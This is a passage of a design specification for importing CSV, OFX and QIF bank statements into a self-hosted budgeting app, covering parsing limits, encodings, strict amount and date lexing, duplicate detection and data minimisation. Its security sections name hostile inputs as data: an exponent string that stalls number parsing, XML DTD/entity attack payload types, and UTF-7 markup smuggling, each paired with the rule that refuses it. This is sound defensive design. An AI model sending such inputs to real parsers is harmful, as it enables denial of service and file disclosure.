# Feature: File import (CSV / OFX / QIF)

- **Slice:** 12
- **Status:** Built (slice 12) — API, schema (V19), the `/import` page, pairing and splitting in
  the ledger, and the user guide. ADR-0037 and ADR-0038 were written before any code. See
  [What slice 12 built](#what-slice-12-built), including where the spec was silent and the stricter
  option was taken, and the deviations from this doc.
- **Owner:** Repository owner
- **Last updated:** 2026-11-25
- **Depends on:** accounts (3), categories (4), transactions (5), and transfers (8) for the pairing
  action (rule 12). It touches bills (7), envelopes (6) and debts (10) only to say what it does
  **not** do to them.
- **Depended on by:** bank connections (16), which reuses the duplicate rules and the
  never-auto-attach rules. Reporting (13), which relies on the transfer-pairing action (rule 12)
  to keep imported transfers out of income and spending.
- **Related:** [ADR-0006](../adr/0006-money-representation.md) (money),
  [ADR-0008](../adr/0008-user-scoped-data-access.md) as amended by
  [ADR-0017](../adr/0017-households-own-financial-data.md) and
  [ADR-0026](../adr/0026-one-household-per-instance.md) (scoping),
  [ADR-0016](../adr/0016-self-hosted-open-source-product.md) (nothing leaves the box),
  [ADR-0020](../adr/0020-bank-connections-use-user-credentials.md) (file import is the baseline),
  [ADR-0022](../adr/0022-multi-currency-display.md) (currency),
  [ADR-0023](../adr/0023-internationalisation.md) (codes over prose),
  [ADR-0025](../adr/0025-bills-are-occurrences-not-generated-transactions.md),
  [ADR-0028](../adr/0028-account-last-four-digits.md) (account identifiers),
  [ADR-0030](../adr/0030-the-runtime-cannot-change-the-schema.md) (runtime role),
  [ADR-0033](../adr/0033-a-transfer-is-a-linked-pair-and-may-cross-currencies.md),
  [ADR-0035](../adr/0035-a-debt-payment-is-a-plan-record-not-a-transaction.md),
  [transactions.md](transactions.md), [accounts.md](accounts.md), [transfers.md](transfers.md)

## Purpose

Typing every purchase by hand is the main reason people give up on a budget. Every bank in every
country will hand over a statement file: a CSV from the website, an OFX or QFX for accounting
software, or a QIF from an older export. Import turns that file into transactions in one of your
accounts. It needs no credentials, no third party and no regulatory status, which is why it ships
before bank connections and why connections are an addition on top of it, not a replacement
([roadmap](../roadmap.md#why-this-order), ADR-0020).

The person importing must be able to trust three things. **Nothing is written until they have
seen exactly what will be written.** Importing the same file twice changes nothing. And a file
from a bank, or from someone pretending to be one, cannot do anything to the instance except
offer rows for them to accept or refuse.

**This is the highest-risk slice on the roadmap**, because the server parses a file it did not
write. The threat model is the [Security considerations](#security-considerations) section, and
it is the reason most of the rules below exist.

## User stories

- As a **member or owner**, I want to drop in last month's statement and see what would be added
  before anything is, so I can stop if the file is for the wrong account or the signs look backwards.
- As a **member**, I want re-importing an overlapping statement to add only the rows that are new,
  so I can export "the last 90 days" every month without thinking about overlaps.
- As a **member**, I want two genuinely identical purchases on the same day (two coffees, same
  price, same shop) to both arrive, and to arrive only once each.
- As a **member** whose bank only offers CSV, I want to tell the app once which column is which and
  have it remember that for this account.
- As a **member** who typed some purchases by hand during the month, I want the import to point out
  rows that look like ones I already entered, instead of silently doubling them.
- As a **member** who moved money to savings, I want to say that the withdrawal from one statement
  and the deposit from the other are one transfer, so reports do not count it as spending and
  income.
- As a **viewer**, I want to see imported transactions like any others. I do not expect to import.

## Prerequisites

At least one unarchived account (slice 3). Transactions (slice 5) supplies the table, the
`external_id` column, the partial unique index `ux_transactions_household_external_id` on
`(household_id, external_id)`, and `Transaction.importedAs(...)`. All of these exist today and were
put there for this slice (`V12__payees_and_transactions.sql`).

## Rules and behavior

### 1. Preview, then commit. Nothing is written by the preview

The flow has two requests. **Decided (decision 10), and recorded as an ADR at the start of
implementation:**

1. **Preview.** The client sends the file, the target account and (for CSV) the column mapping.
   The server parses it, classifies every row, and returns a summary, the rows that need a
   decision, a sample, and a **`previewDigest`**. **It writes nothing**: no transaction, no payee,
   no staging row, no temp file. The precedent is the debt payment preview
   ([debt-plan.md](debt-plan.md), `POST /api/debts/{id}/payments/preview`).
2. **Commit.** The client sends the **same file and options again**, plus the user's decisions and
   the `previewDigest`. The server parses the file again through **the same code path** and
   recomputes the digest. If the digest matches, it writes every accepted row **in one database
   transaction**. If it does not match, it writes nothing and answers `409 import-preview-stale`.

Why a re-upload instead of keeping state on the server:

- **Nothing parsed from the file exists on the server between the two requests.** A staging table
  would persist financial data from files the user then abandons, which needs an expiry job, would
  appear in every backup in the meantime, and would have to be included in household deletion
  (domain invariant 6). An in-memory draft is lost on restart and is unbounded memory that one
  user controls.
- **The client never supplies parsed rows.** If commit took rows from the client, the server would
  be writing whatever the client said and the preview would be decoration. Because commit
  re-parses, what is written is always what the server read from the file.
- **The cost** is uploading the file twice. At the 5 MiB cap (decision 1) that is acceptable on a
  phone.

**What the digest is.** It is SHA-256 over a canonical serialisation of the target account id,
the account's currency, and for every row in file order: its record number, classification,
date, amount, payee text, note text and `external_id`. It deliberately excludes the account's
current balance, so a member typing an unrelated transaction between preview and commit does not
make the preview stale. **It is an integrity check for an honest user's screen, not a security
boundary.** A client that forges it gains nothing, because the server only ever writes rows it
parsed itself into an account the caller may already write to. Treat it as such and do not give
it an HMAC: there is no attacker it would stop.

**Commit is idempotent on the digest.** `import_batches.preview_digest` is unique per household.
If a commit times out and is retried after the first attempt succeeded, the server finds the
existing batch and returns it with `200` instead of creating anything. That meets the
`Idempotency-Key` intent in [api-style.md](../guides/api-style.md#idempotency) without a header,
and the header does not exist anywhere in the codebase today (see Implementation notes).

**Commit is all or nothing.** Any failure (a unique-index collision from a concurrent import, an
account archived since the preview, a constraint violation) rolls back every row and the batch
record. There is no partially imported file.

### 2. Formats accepted in v1

| Format | Recognised by | Notes |
|---|---|---|
| **OFX 1.x** (SGML), including **QFX** | Header block starting `OFXHEADER:100` | QFX is OFX with Intuit extensions. Treated as OFX, and unknown `INTU.*` elements are ignored |
| **OFX 2.x** (XML), including QFX | `<?xml ...?>` followed by `<?OFX OFXHEADER="200" ...?>` | |
| **QIF** | First non-blank line `!Type:Bank`, `!Type:CCard`, `!Type:Cash`, `!Type:Oth A` or `!Type:Oth L` | |
| **CSV** | Declared by the client and not matched by the sniffing above | Delimiter `,` `;` `\t` or `\|` |

- The request **declares** the format and the server **verifies** it by sniffing. A mismatch is
  `400 import-format-mismatch`. The server never decides "this is probably CSV" on its own, and
  never tries several parsers in turn on the same bytes.
- **One statement for one account per file.** An OFX with more than one `STMTRS` or
  `CCSTMTRS`, or a QIF with an `!Account` list naming more than one account, is
  `422 import-multiple-accounts`. The canvas's own fictional changelog lists *"multi-account OFX"*
  and CAMT.053 as later additions, which matches this.
- **Refused outright:** OFX `SECURITY` other than `NONE` (encrypted), OFX `COMPRESSION` other than
  `NONE`, QIF `!Type:Invst`, any archive (`.zip`, `.gz`), and any request with a
  `Content-Encoding` other than `identity` (`415`). Investment QIF carries buys, sells and share
  quantities that this ledger cannot represent, and importing only its cash column would be a
  silently wrong ledger.
- **One file per preview** (decision 9), although the canvas's "Choose files" is plural.

### 3. Limits are enforced before parsing

The limits below are decided (decision 1). They are fixed configuration under
`budgetowl.import.*`, not per-request values. The order is the point: **bytes are counted before
anything decodes them, and lines are counted before anything parses them.**

| Limit | Value | Enforced where | When exceeded |
|---|---|---|---|
| File size | **5 MiB** decoded | (a) nginx `client_max_body_size` on `location /api/imports` only, sized for base64 (7m); (b) a request filter that refuses a declared `Content-Length` over the cap and counts streamed bytes, so a chunked body is caught too; (c) checked again after base64 decode | `413 import-file-too-large` |
| Empty file | 0 bytes, or only whitespace | after decode | `400 import-file-empty` |
| Physical lines | CSV 12,000; QIF 200,000 | a pre-scan over the decoded bytes, **before** any CSV or QIF parser runs. QIF needs the higher figure because one record is several lines (`D`, `T`, `P`, `M`, `C`, `^`, plus address and split lines) | `422 import-too-many-rows` |
| Physical line length (CSV, QIF) | 4 KiB | same pre-scan | `400 import-file-malformed`, reason `line-too-long` |
| Transactions per file | **10,000** | the parser, counting records | `422 import-too-many-rows`. **The whole file is refused, never truncated.** Truncating silently drops a household's money |
| CSV columns | 64 | CSV reader | `400 import-file-malformed`, `too-many-columns` |
| CSV preamble lines before the header | 20 | mapping validation | `400 validation-failed`, field `options.headerRow` |
| OFX element nesting | 32 | tokenizer / StAX loop | `400 import-file-malformed`, `too-deep` |
| OFX elements | 200,000 | tokenizer / StAX loop | `400 import-file-malformed`, `too-many-elements` |
| OFX tag name / leaf text | 64 chars / 1 KiB | tokenizer / StAX loop | `400 import-file-malformed`, `element-too-long` |
| Text handed to the date or amount lexer | 64 chars | before lexing | row error |
| Parse deadline | 15 s wall clock, checked every 256 records | parser loop | `422 import-file-too-complex` |
| Concurrent parses | 1 per user, 2 per instance | a semaphore around preview and commit | `429 rate-limited` with `Retry-After` |
| Previews plus commits | 30 per user per 10 minutes | an `ImportRateLimiter` in the shape of `TermsSolveRateLimiter`: in memory, per instance, keyed by user id | `429 rate-limited` |

Why each one exists:

- **The size cap has to be in three places**, and the current deployment fails without that.
  `frontend/nginx.conf` sets no `client_max_body_size`, so nginx's default of 1 MiB applies to
  every `/api` request today. An import of a 1.2 MiB statement would get an nginx `413` page, not a
  problem response, and `ng serve`'s proxy would not reproduce it. Self-hosters who put their own
  reverse proxy in front also have their own limit, so the user guide must explain a `413` there.
- **Line limits apply to CSV and QIF only.** Some banks write OFX 2.x as a single line with no
  newlines, so a line-length cap would refuse legitimate files. For OFX the equivalents are the
  element, depth and leaf-length caps.
- **The row cap bounds everything downstream:** payees created per import, rows inserted in one
  transaction, the size of the preview response, and the length of the decision list a commit may
  carry.
- **Two parses per instance** because the instance may be a small single-board computer.
  `backend/Dockerfile` gives the JVM 75% of RAM with the serial collector.

### 4. Character sets

Bank files arrive in whatever encoding the bank's software used. The rule is **an allowlist and no
silent guessing**:

1. A **BOM** decides it: UTF-8, UTF-16LE or UTF-16BE. Spreadsheet exports of "Unicode text" are
   commonly UTF-16LE with a BOM.
2. Otherwise a **declaration** decides it: the OFX 1.x `ENCODING` and `CHARSET` header lines, or the
   OFX 2.x XML declaration. The declared value must be in the allowlist, or the file is
   `422 import-encoding-unsupported`.
3. Otherwise **strict UTF-8** is tried (`CodingErrorAction.REPORT`, not `REPLACE`). If every byte
   decodes, it is UTF-8.
4. Otherwise the server **does not guess**. The preview comes back with `charset: null`, the
   allowlist, and a few decoded sample cells per candidate, and the user picks. Windows-1252 is
   pre-selected because it is the most common fallback in bank exports, but it is not applied
   without that choice.

The **allowlist** is UTF-8, UTF-16LE, UTF-16BE, windows-1250, windows-1251, windows-1252,
ISO-8859-1, ISO-8859-2 and ISO-8859-15. It is extended by adding a name to it, with a test. It is
**never** `Charset.forName(whateverTheFileSaid)`. **UTF-7 is never accepted**, whatever the file
declares: it encodes `<` and `>` as innocent-looking ASCII and is the classic way to slip markup
past a filter. EBCDIC code pages and UTF-32 are not accepted either. A single-byte charset maps an
undefined byte (0x81 in windows-1252, for example) to a decode **error**, never to U+FFFD.

After decoding, every text value that will be stored goes through the same normaliser, in this
order:

- **A NUL byte anywhere in the file refuses the file** (`400 import-file-malformed`, `binary`).
  It means binary content, or UTF-16 decoded as something else.
- Unicode **NFC** normalisation, so "é" typed two ways is one payee.
- Removal of C0 and C1 control characters (CSV keeps tab as a delimiter only), of zero-width
  characters (U+200B to U+200D, U+FEFF inside text), and of **bidi embedding, override and isolate
  controls** (U+202A to U+202E, U+2066 to U+2069). LRM and RLM (U+200E, U+200F) are kept, because
  legitimate right-to-left payee names use them (ADR-0023).
- Whitespace collapsed to single spaces, then trimmed.

### 5. Reading each format

#### OFX 1.x (SGML): a purpose-built tokenizer, not an SGML or XML parser

- The header block (`OFXHEADER`, `DATA:OFXSGML`, `VERSION`, `SECURITY`, `ENCODING`, `CHARSET`,
  `COMPRESSION`, `OLDFILEUID`, `NEWFILEUID`) is read line by line, with each key at most once.
  An unknown key or a missing required key is `400 import-file-malformed`, `header`.
- The body is read by a **small tokenizer written for OFX**: `<NAME>` opens an aggregate or a
  leaf, `</NAME>` closes one, and leaf text runs to the next `<`. It knows the aggregates this
  feature reads (`OFX`, `BANKMSGSRSV1`, `CREDITCARDMSGSRSV1`, `STMTTRNRS`, `STMTRS`, `CCSTMTRS`,
  `BANKTRANLIST`, `STMTTRN`, `LEDGERBAL`, `BANKACCTFROM`, `CCACCTFROM`) and skips everything else
  without interpreting it.
- **It has no DTD, no entity declarations and no marked sections.** `<!` anywhere in the body
  (`<!DOCTYPE`, `<!ENTITY`, `<![CDATA[`) refuses the file: `400 import-file-malformed`, `dtd`.
- In leaf text, only `&amp;` `&lt;` `&gt;` `&quot;` `&apos;` and numeric character references to
  allowed code points are decoded. Any other `&name;` is a row error, never looked up.
- **Rejected alternative:** rewriting SGML into XML (closing the unclosed leaves) and handing the
  result to an XML parser. It is the common shortcut. It inherits every XML parser risk below, and
  the auto-closing heuristics are fragile against exactly the malformed input an attacker sends.

#### OFX 2.x (XML): StAX with DTDs refused

- Parsed with the JDK's StAX `XMLInputFactory`, configured **per factory instance** (never through
  system properties, which would affect the whole JVM):
  - `XMLInputFactory.SUPPORT_DTD = false`
  - `XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES = false`
  - `XMLConstants.ACCESS_EXTERNAL_DTD = ""` and `XMLConstants.ACCESS_EXTERNAL_SCHEMA = ""`
  - `XMLInputFactory.IS_COALESCING = false`, so leaf-length limits apply per text event
- **A `DTD` event refuses the file** (`400 import-file-malformed`, `dtd`), even when the parser
  would otherwise ignore it. Flags alone have been bypassed before, and a statement has no
  legitimate reason to carry a DOCTYPE. Billion-laughs, quadratic-blowup and external-entity
  payloads all need a DTD, so all of them stop here.
- **An entity reference is an error**, because nothing is declared. Only the five predefined
  entities and character references are expanded.
- Processing instructions other than the leading `<?OFX ...?>` are ignored. XInclude does not
  apply to StAX. **Not** DOM, **not** JAXB unmarshalling straight from bytes, and **not** any XML
  library added to the build for this feature without its own review.
- The `<?OFX ...?>` header must say `SECURITY="NONE"`. Its other fields are checked for shape.

#### What is read from OFX, and what never leaves the parser

| Element | Used for |
|---|---|
| `STMTTRN/DTPOSTED` | the transaction date (see Dates) |
| `STMTTRN/TRNAMT` | the amount (see Amounts) |
| `STMTTRN/FITID` | duplicate detection (see Duplicates). Hashed before storage |
| `STMTTRN/NAME` or `PAYEE/NAME` | payee |
| `STMTTRN/MEMO` | note, when it differs from the payee |
| `STMTRS/CURDEF` | must equal the account's currency, else `422 import-currency-mismatch` |
| `LEDGERBAL/BALAMT`, `DTASOF` | shown in the preview as "your bank says", **never stored** |
| `BANKACCTFROM/ACCTID`, `CCACCTFROM/ACCTID` | compared in memory with the target account's `lastFour` to produce `accountHint`, then **discarded**. Never stored, logged or returned |

These **are never stored, logged or returned**: `ACCTID` (a full account number), `BANKID` or
`BRANCHID` (sort code or routing number), `SIGNONMSGSRSV1` (which may include the institution's
name and the session), `INTU.USERID` (which some QFX files carry and which can be the user's
online-banking username), `AVAILBAL`, `TRNTYPE`, `SIC`, `CHECKNUM`, `REFNUM`, `ORIGCURRENCY` and
`CURRENCY`. ADR-0028 decided the most the app stores about an account number is four digits, and a
statement file must not widen that.

#### QIF

- Records end with `^`. Fields: `D` date, `T` or `U` amount (if both are present they must agree,
  else row error), `P` payee, `M` memo (becomes the note), `C` cleared flag, `N` check number
  (ignored), `L` category (ignored, see Out of scope), `A` address lines (**dropped**: a payee's
  postal address is personal data the ledger has no use for), and the split lines `S`, `E` and `$`
  (ignored: the record imports as **one** row for its `T` total, because splitting is out of scope
  in [transactions.md](transactions.md)).
- A record with no `D` or no `T` or `U` is a row error. A complete final record with no closing `^`
  is accepted. Unknown field letters are ignored.
- `!Option:` lines are ignored. `!Type:Cat`, `!Type:Class` and `!Type:Memorized` list sections are
  skipped. Exactly one transaction section is accepted.

#### CSV: RFC 4180, with the mapping supplied by the user

- Quoting per RFC 4180: a quoted field may contain the delimiter, `""` and line breaks. **An
  unclosed quote is bounded by the line-length pre-scan and the record-length check**, so it
  cannot swallow the rest of the file into one field.
- The **mapping** is part of the request, validated as a DTO with Bean Validation, and
  re-validated against the file:
  - `delimiter`: one of `,` `;` `\t` `|`
  - `headerRow`: 0 to 20 (0 means no header)
  - `charset`: from the allowlist
  - `columns`: a role for some column indexes. Roles: `DATE` (required, exactly one); either
    `AMOUNT` (one signed column) **or** `DEBIT` plus `CREDIT` (two unsigned columns, exactly one
    of them non-empty per row) **or** `AMOUNT` plus `DIRECTION` (with the two values that mean in
    and out, e.g. `CR` and `DR`); then optionally `PAYEE`, `NOTE` (at most two, joined with " · "),
    `REFERENCE` (a bank-supplied transaction id, used for duplicates) and `CURRENCY` (each row must
    equal the account's currency). A column has at most one role. Indexes must be inside the
    file's column count.
  - `dateFormat`: from the allowlist in Dates
  - `decimalSeparator`: `.` or `,`. `groupingSeparator`: none, `,`, `.`, space, NBSP, U+202F or `'`.
    It must differ from the decimal separator
  - `invertSign`: boolean, applied after parsing. For card exports that list charges as positive
- The server **suggests** a delimiter, header row, date format and separators from the first 50
  records, and returns them with the preview. The user confirms them. A suggestion is never
  applied without appearing on screen first.
- A row with fewer columns than the highest mapped index is a row error. Extra columns are
  ignored.
- **A saved mapping** (the canvas's "Saved column mappings") is stored per account, holds only the
  settings above plus the header labels it was made against, and is pre-selected next time. If the
  new file's header labels differ, the preview says the bank may have changed its export format
  and does not apply the mapping silently.

### 6. Dates

- **The stored value is a calendar date** (`transactions.date`), so no time zone is ever applied.
  OFX `DTPOSTED` looks like `20260801120000.000[-5:EST]`. The first eight characters are the
  date, the rest is checked for shape and then ignored. **Converting it to an instant and back
  would move transactions near midnight into the neighbouring day**, and sometimes into the
  neighbouring month. `DTPOSTED` is used rather than `DTUSER` because the specification requires
  it and `DTUSER` is optional. That is an assumption the owner may overrule.
- **CSV and QIF date formats come from an allowlist**, not from a pattern the user types:
  `uuuu-MM-dd`, `dd/MM/uuuu`, `MM/dd/uuuu`, `d/M/uuuu`, `M/d/uuuu`, `dd.MM.uuuu`, `dd-MM-uuuu`,
  `uuuuMMdd`, plus QIF's `M/d/yy`, `M/d'yy` and `d/M/yy`. Month names are not accepted in v1
  (they are language-dependent, ADR-0023).
- **`ResolverStyle.STRICT` with `uuuu`, never `yyyy`.** Verified on the JDK in this repository on
  2026-11-25:
  - the default `SMART` resolver parses `2026-02-30` as **`2026-02-28`**, a silently wrong date;
  - `STRICT` with `yyyy` refuses **every** date, because `yyyy` is year-of-era and needs an era;
  - `STRICT` with `uuuu` parses `2026-08-01` and refuses `2026-02-30`.
- **ASCII digits only.** Text with other digit characters (Arabic-Indic `٢٠٢٦`, full-width
  digits) is a row error. The same rule as `lastFour` in [accounts.md](accounts.md).
- **Ambiguity is the user's to resolve.** If more than one allowlisted format parses every row
  (every day is 12 or less, so `dd/MM` and `MM/dd` both work), the preview returns
  `dateFormat: null` with the candidates, and commit refuses until one is chosen. If only one
  candidate parses every row, it is suggested.
- **Two-digit years** fall in the 100-year window ending at next year, measured from the injected
  `Clock`. The preview shows the resolved four-digit dates.
- **Range:** from 1900-01-01 to today plus 31 days, using the injected `Clock`. Outside that range
  is a row error (`row-date-out-of-range`). The upper margin allows for pending rows a bank dates
  ahead and for time-zone differences between the server and the user.
- Spreadsheet serial dates (`45678`) are a row error. They are not guessed.

### 7. Amounts: text to `BigDecimal` through one strict lexer, never through `double`

ADR-0006. **No amount from a file is ever given to `Double.parseDouble`, `Float`, `NumberFormat`
or `DecimalFormat`, and raw file text is never given to `new BigDecimal(...)` or to
`AmountText.parse`.** Each of those accepts something it must not. Verified on this repository's
JDK on 2026-11-25:

| Input | What it does | Why it matters |
|---|---|---|
| `1E+10000000` (11 characters) | `new BigDecimal` accepts it, `AmountText`'s scale check passes it (scale −10,000,000), and `Money.of`'s `setScale(4)` then builds a 10-million-digit number in **≈ 4.4 s of CPU** | One cell is a denial of service. Ten thousand rows of it is an outage. The JSON API is protected only by each DTO's `@Pattern`, and a file has no `@Pattern` |
| `١٢٣` | `new BigDecimal` returns `123` | Non-ASCII digits parse as numbers |
| `0x1p3`, `Infinity` | `Double.parseDouble` returns `8.0` and `Infinity` | Hex floats and non-finite values |
| `1.234,56` | `NumberFormat.getInstance(GERMANY).parse` returns a **`Double`** | The natural way to "handle locales" goes through binary floating point |
| `12abc` | `NumberFormat.parse` returns `12` | Lenient parsing silently drops garbage |

The lexer, in order:

1. Reject text longer than 64 characters. Trim ASCII whitespace, NBSP and U+202F.
2. Optional currency: a leading or trailing ISO code or symbol is accepted **only if** it is the
   account's own currency. Anything else is `row-currency-mismatch`.
3. Sign, from one of: a leading `-` `+` or U+2212 (minus sign); a trailing `-`; enclosing
   parentheses (accounting negative); or, for CSV with a `DIRECTION` column, the mapped value.
   More than one sign marker is a row error.
4. Remove the configured grouping separator. Then the remainder must match
   **`^[0-9]{1,15}([.,][0-9]{1,4})?$`**, using the configured decimal separator only. No exponent,
   no second decimal separator, ASCII digits only. That regex has no nested quantifiers and runs
   on at most 64 characters, so it cannot backtrack badly.
5. Build the canonical string `-?digits(.digits)?` and only then call `new BigDecimal(canonical)`.
   Fifteen integer digits and four fraction digits fit `NUMERIC(19,4)` exactly.
6. More than four decimal places is a row error (`row-amount-too-precise`), **never rounded**. The
   same rule as [transactions.md](transactions.md) rule 3.
7. Apply `invertSign`.
8. **Zero** is not imported. Banks include zero-amount informational rows; the database refuses
   them (`ck_transactions_amount_nonzero`) and they move no money. They are counted in the preview
   as "not imported: zero amount", so they are not silently missing.

**The sign convention is shown, not assumed.** OFX `TRNAMT` is signed from the account holder's
point of view, negative meaning money out, for bank and card statements alike. Some banks get card
statements backwards, and CSV exports vary. So the preview always shows money-in and money-out
totals separately, and for OFX it shows the bank's `LEDGERBAL` next to what the account's balance
would be after import. A file with inverted signs therefore shows a difference of twice the
statement's movement on the first screen.

### 8. Payee, note, status, category

- **Payee:** the normalised payee text, cut to the first 80 code points at a code-point boundary to
  fit `ck_payees_name_length`. Get-or-create, case-insensitively, through the same household-scoped
  path a typed transaction uses ([transactions.md](transactions.md) rule 5). Blank means no payee,
  which is allowed. "STARBUCKS #1234" becomes its own payee. Merging it with "Starbucks" is the
  payee-normalisation work that [transactions.md](transactions.md) defers to reporting.
- **Note:** OFX `MEMO`, QIF `M`, or the CSV `NOTE` columns, normalised and cut to 500 code points
  (`ck_transactions_note`). It is dropped if it equals the payee text.
- **Truncation is never silent.** The preview shows the stored value, and rows that were cut are
  marked.
- **Status: every imported row is `CLEARED`.** A statement lists what the bank processed. QIF's
  `R` and `X` (reconciled) also become `CLEARED`, because `RECONCILED` belongs to reconciliation and
  no caller may set it ([transactions.md](transactions.md) rule 9).
- **Category: none, unless a rule files it (#97, 0.7.0).** A plain row (not adopted, not a card
  payment or pairing) that meets one of the household's rules is filed and/or renamed by the first
  rule it meets ([transaction-rules.md](transaction-rules.md)); every other row arrives in **"Needs
  a category"**, the work queue the ledger already shows (transactions rule 4). The preview lists
  the rows a rule will change (`rules`, bounded like `attention`), and the commit's optional
  `skipRules: [row]` saves chosen rows as the file has them. A rule changed between preview and
  commit acts as it stands at commit; the digest does not cover rules.
- **Archived account:** `409 account-archived` at preview and at commit, the same rule as
  transactions rule 6.
- **The account is chosen by the user, never inferred from the file.** `accountHint` only warns.

### 9. Duplicate detection

The file's own identifier is used where it has one, a fingerprint where it does not, and a looser
"looks like" check flags rows the user decides on.

#### Tier 1: exact duplicates (skipped, not offered)

Every imported row gets an `external_id` of the form **`<scheme>:<64 hex characters>`**, where the
hex is SHA-256 over a length-prefixed canonical tuple. The schemes:

| Scheme | When | Tuple hashed |
|---|---|---|
| `ofx1` | OFX row with a `FITID` that is unique within the file | account id, `FITID` |
| `ref1` | CSV with a mapped `REFERENCE` column, value unique within the file | account id, reference |
| `fp1` | everything else: QIF, CSV without a reference, OFX with a blank or repeated `FITID` | account id, date, amount at scale 4, case-folded normalised payee text, **occurrence ordinal** |

A row whose `external_id` already exists in the household is an **exact duplicate**. It is counted
and listed, it is never written, and it cannot be included by an override.

Three properties make this correct, and each was a real choice:

- **The account id is inside the hash.** `ux_transactions_household_external_id` is unique per
  **household**, but an OFX `FITID` is only unique per account at one bank. Two accounts at two
  banks can both have `FITID` `20260801001`. Storing the raw `FITID` would make the second account's
  real transaction look like a duplicate of the first's and **silently drop it**. Hashing the
  account id in keeps the existing index correct without a migration to it.
- **Hashing gives a fixed length and stops the identifier being stored as written.** A hash is 69
  characters, inside `ck_transactions_external_id`'s 200, and some banks put account numbers inside
  `FITID`s. **It is not a confidentiality control**: the inputs are low-entropy and anyone with the
  database has the transactions anyway. It must not be described as one.
- **The occurrence ordinal is what makes genuinely identical rows work.** The ordinal of a row is
  how many earlier rows **in the same file** have the same (date, amount, payee) tuple, plus one.
  Two £3.50 coffees on 3 August at the same shop get ordinals 1 and 2, so both import. Importing
  the same file again produces ordinals 1 and 2 again, so both are skipped. A later statement that
  overlaps 3 August and contains the same two coffees skips both. One taken mid-afternoon with only
  the first coffee, followed by a full one, imports the second coffee exactly once. Reordering rows
  in the file does not matter, because the ordinal counts identical tuples rather than positions.
  The preview explains identical rows ("2 identical rows on 3 Aug: both will be imported. Banks list
  the same purchase twice when it happened twice"), so nobody excludes one thinking it is a mistake.

The canvas's file-import card says *"duplicates matched on date, amount and payee"*. Tier 1 `fp1`
is exactly that, made safe for identical rows by the ordinal and scoped to one account.

**Where a fingerprint is wrong, and what covers it.** A bank that changes a row's description
between two exports (pending text replaced by posted text) or regenerates `FITID`s produces a new
`external_id` for the same transaction. Tier 2 catches most of these. A bank that reuses a `FITID`
for two different transactions in **different** files makes the second look like an exact duplicate.
That is an accepted risk (see Security considerations), and the row can be typed by hand.

A `FITID` (or `REFERENCE`) that repeats **within one file** for rows whose content differs is
treated as unreliable: every row sharing it falls back to `fp1`, and the preview says the bank
reused an identifier.

#### Tier 2: suspected duplicates (flagged; the user decides)

A new row is a **suspected duplicate** when an existing transaction in the **same account** has an
equal amount (`compareTo`) and a date within ±3 days, whatever its origin. That is chiefly a
transaction the person **typed by hand**, which has no `external_id` and so can never match tier
1. Matching is **one to one**: each existing transaction can be claimed by at most one imported
row, closest date first. Otherwise one typed coffee would suppress two imported ones. Transfer legs
are included as candidates, because a transfer typed through "Move money" often appears again in
the statement.

Suspected rows are listed with the transaction they resemble, and are **excluded by default**
(decision 3), with a visible count and one-click "include all". The user can flip each one, or all
of them, before committing.

#### What re-import does to a row someone edited or deleted

- **Edited** (category, payee, note, even amount): its `external_id` is unchanged
  (`updatable = false`), so it stays an exact duplicate and the edit stands. The user's correction
  always beats the file.
- **Deleted:** its `external_id` went with it, so the next overlapping import offers it again as
  new (decision 6).

### 9a. A balance correction is never a match (#133)

*Correct balance* records a marked row (`transactions.balance_correction`, ADR-0065) for the gap
between Nightjar Budget and the bank. The statement the person is correcting against is often the very
file they import next, so the correction must not be mistaken for one of its lines: the
"looks already recorded" check (`findInAccountBetween`) and the pairing candidates
(`findUnpairedBetween`) leave it out. A statement line with the same date and amount as a correction
is therefore offered as **new**, never as a match to adopt, and the correction is never paired into a
transfer. It has no `external_id` and no import batch, so it is also never a tier-1 duplicate and an
undo of a batch never removes it.

### 10. What import never does

- **Never attaches a row to a bill occurrence, an envelope entry or a debt payment.** Those links
  are the household's to make (ADR-0025, ADR-0035, and the envelopes rule that a transaction never
  files itself). ADR-0035 rejected an automatic ledger write for debt payments precisely because
  import was coming. Import arriving must not reintroduce the automatic match from the other side.
- **Never creates a transfer, and never guesses that two rows are one.** A person pairs them with
  the ledger action in rule 12 (decision 7).
- **Never sets a category of its own.** Only the household's rules do, on plain rows, as rule 8
  says (#97, ADR-0076).
- **Never contacts anything off the instance** (ADR-0016). No institution lookup, no logo fetch,
  no currency rate, and no URL inside the file is ever dereferenced.

### 10a. Shared to the phone app from a bank app (#119)

On Android and iOS, a statement file shared or opened from another app opens the phone's Import
screen with the file loaded. It is the **same flow and the same limits**: the person picks the
account, the format comes from the name, the 5 MiB cap applies (over it is refused, not cut), and
nothing is written until they confirm the preview. The phone reads the file into memory and does not
store it. No API change. Details and the native security controls: `mobile-app.md`, *As built (#119)*.

### 11. The raw file is never stored

Decided (decision 10), and recorded as an ADR at the start of implementation.

The file exists in the API process's memory for the length of one request, and then it is gone.
It is not written to the database, to a volume, or to a temp file. Its name and its hash are not
stored either.

Why:

- **It holds more than the ledger does.** A statement carries the full account number, the
  sort code or routing number, sometimes the holder's name and postal address, running and
  available balances, and in some QFX files the online-banking username. The ledger keeps none of
  these, and ADR-0028 limited the stored account identifier to four digits on purpose. Keeping the
  file would undo that decision for every account that is ever imported.
- **Everything stored is in every backup**, and the operator can read all of it (ADR-0026).
- **A second copy of the same transactions eventually disagrees with the ledger**, the moment
  someone edits a row.
- **It adds retention and deletion obligations**: household deletion (domain invariant 6), and an
  answer to "how long do you keep my bank statements?" The only safe answer to that is "we don't".

**The cost, accepted:** a file imported with a parser bug cannot be re-processed after the fix. The
user re-downloads it from their bank, which they can always do.

**What makes "never on disk" true, not merely intended:**

- The file travels as a base64 field inside a JSON body, not as `multipart/form-data` (rejected
  alternative below). Spring Boot's multipart support writes parts to the temp directory by default
  (`spring.servlet.multipart.file-size-threshold` is 0 B), so the multipart path would leave
  statements in the container's `/tmp`. That is exactly the failure that goes unnoticed, because
  nothing reads `/tmp`.
- No heap dump is configured (`backend/Dockerfile` sets no `HeapDumpOnOutOfMemoryError`). An
  operator who adds one accepts that a dump taken during an import contains the file (accepted
  risk).
- The canvas's Admin · Storage page keeps "raw payloads … the provider's response bodies, kept only
  for debugging a bad import". That describes **bank connections** (slice 16), not files. This
  section does not decide slice 16, but slice 16 should have to argue against it.

### 12. Pairing two rows into a transfer

A transfer between your own accounts arrives as two ordinary rows, one in each account's statement,
usually in different files on different days. Import cannot know they are one transfer and does not
guess. So slice 12 ships a **manual ledger action, "these two rows are one transfer"**, that turns
two existing transactions into a linked pair under ADR-0033 (decision 7). Reporting (13) depends on
